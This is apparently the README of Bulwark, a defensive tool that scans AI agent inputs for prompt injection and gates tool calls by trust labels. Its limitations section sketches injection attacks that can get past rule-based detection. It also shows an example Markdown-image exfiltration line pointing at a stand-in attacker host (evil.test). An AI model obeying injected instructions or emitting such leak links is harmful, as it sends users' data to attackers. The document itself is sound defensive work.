# Bulwark

**A firewall that blocks prompt injection in AI agent inputs, tool outputs, and tool calls.**

Bulwark sits at two enforcement boundaries:
1. **Inbound Content (`scanContent`)** — inspects untrusted text (emails, web pages, tool results) for instruction overrides, hidden text, encoded payloads, and role-spoofing markers in under 20 ms p95.
2. **Outbound Tool Calls (`guardToolCall`)** — enforces a strict deny-by-default policy, argument constraints, trust-label provenance (`external`-only content cannot authorize `sensitive` tools), and human-in-the-loop approvals.

---

## Quick Start

```bash
npm install
npm test
npm run eval
npm run demo
```

### Run the HTTP Proxy + Security Dashboard

```bash
# Terminal 1: Start Bulwark proxy (default http://127.0.0.1:8787)
npm run proxy

# Terminal 2: Start the React Dashboard (http://127.0.0.1:5173)
cd dashboard && npm install && npm run dev
```

---

## SDK Usage

```ts
import { createBulwark, loadPolicyFromFile, tagSpan } from "bulwark";

const bulwark = createBulwark({
  policy: loadPolicyFromFile("./policies/default.policy.json")
});

const scan = bulwark.scanContent(untrustedEmailBody, "external");
if (scan.verdict === "block") {
  throw new Error("Blocked prompt injection");
}

const guard = bulwark.guardToolCall({
  tool: "send_email",
  arguments: { to: "ops@company.com", subject: "Alert", body: "Ready" },
  contextSpans: [tagSpan(untrustedEmailBody, "external")]
});
// -> guard.allowed === false (SENSITIVE_TOOL_EXTERNAL_ONLY)
```

---

## What Bulwark Does NOT Protect Against

Security controls are only trustworthy when their boundaries are stated plainly:

- **No 100% guarantee against novel prompt injection.** Rule-based detectors catch known patterns, obfuscation, and delimiter spoofing, but paraphrased or domain-specific social engineering can bypass static rules. Use the pluggable `ClassifierPlugin` hook for semantic defense-in-depth.
- **Compromised or malicious `user` / `system` prompts.** Trust labels assume `system` and `user` spans represent authorized principals. If an attacker already controls the user's session, trust-label separation alone will not stop them.
- **Direct model exfiltration via non-tool channels.** If an agent renders untrusted Markdown images (`![](https://evil.test/?leak=...)`) in a chat UI, client-side CSP and Markdown sanitization are still required.
- **Side-channel or indirect multi-step exfiltration across allowed read-only tools.** Policy rules govern individual calls; rate limiting and egress network controls remain necessary.

See [`docs/THREAT_MODEL.md`](./docs/THREAT_MODEL.md) for the full threat model.
